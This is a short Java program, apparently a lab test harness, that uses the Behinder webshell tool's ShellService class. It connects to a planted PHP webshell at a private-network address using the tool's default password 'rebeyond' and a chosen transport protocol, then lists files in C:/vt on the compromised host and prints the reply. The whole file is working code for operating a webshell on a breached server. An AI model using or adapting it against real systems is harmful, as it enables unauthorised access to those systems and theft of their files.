import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

public class T3 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", "http://192.168.142.137:8085/a_round2_form_encresp.php");
        sh.put("type", "php");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 39);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        JSONObject ls = svc.listFiles("C:/vt");
        System.out.println("STATUS=" + ls.getString("status"));
        String msg = ls.getString("msg");
        System.out.println("MSG-LEN=" + msg.length());
        System.out.println("MSG-HEAD=" + msg.substring(0, Math.min(400, msg.length())));
    }
}
